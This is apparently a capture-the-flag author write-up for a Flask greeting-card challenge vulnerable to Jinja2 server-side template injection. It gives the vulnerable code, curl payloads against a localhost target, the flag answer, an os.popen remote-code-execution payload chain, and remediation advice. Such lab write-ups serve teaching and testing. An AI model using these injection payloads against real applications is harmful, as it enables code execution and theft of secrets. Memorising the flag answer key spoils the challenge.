# AUTHOR_WRITEUP — Template Me (Challenge 09)

## 1. Challenge Overview
Greeting card service. User input `name` inserted via f-string into `render_template_string`. Classic Jinja2 SSTI.

## 2. Intended Vulnerability
Server-Side Template Injection (SSTI) — Jinja2.

## 3. Vulnerable Code
`app.py:greet()`:
```python
name = request.form.get("name", "guest")[:200]
template = f"Hello, {name}! Welcome..."
rendered = render_template_string(template)
```
User string becomes part of Jinja2 template source.

## 4. Why it is Vulnerable
No sanitization/escaping of `{{ }}` before template compilation. Jinja2 evaluates any `{{ expr }}` in the template string. `render_template_string` is called on attacker-controlled content.

## 5. Intended Attack Path
```
POST /greet name=Riku → "Hello, Riku!..."
→ POST name={{7*7}} → "Hello, 49!..." confirms SSTI
→ POST name={{config}} → leaks app.config including FLAG/config.SECRET_KEY
→ POST name={{config.FLAG}} or {{config['FLAG']}} → flag
```

## 6. Example Exploitation
```bash
curl -X POST -d "name={{7*7}}" http://localhost:8009/greet | grep 49
curl -X POST -d "name={{config}}" http://localhost:8009/greet
curl -X POST -d "name={{config.FLAG}}" http://localhost:8009/greet
# → OWL{sst1_fl4sk_j1nj4_pwn3d_9c4e7a}
# also: {{self.__init__.__globals__}} or {{request}} work but intended is config.FLAG
# RCE chain also possible but not needed: {{self.__init__.__globals__.__builtins__.__import__('os').popen('cat /app/flag.txt').read()}}
```
Tested payload: `{{config.FLAG}}` returns flag in greeting card.

## 7. Flag Location
`/app/flag.txt` and `app.config["FLAG"]` → `OWL{sst1_fl4sk_j1nj4_pwn3d_9c4e7a}`. Not in homepage source, only via SSTI reading config.

## 8. Expected Result
`{{config.FLAG}}` yields flag text in response.

## 9. Difficulty Reasoning
Medium: requires SSTI identification (`{{7*7}}`) then exploring context (`config`). Easy once concept known, but two steps vs simple bypass.

## 10. Remediation
- Never pass user input to `render_template_string`. Use `render_template` with variables: `render_template_string("Hello, {{name}}!", name=name)`.
- Auto-escape, sandbox Jinja2, or use `jinja2.sandbox.SandboxedEnvironment`.
- Treat templates as code — whitelist/escape `{{`, `}}`, `{%`.
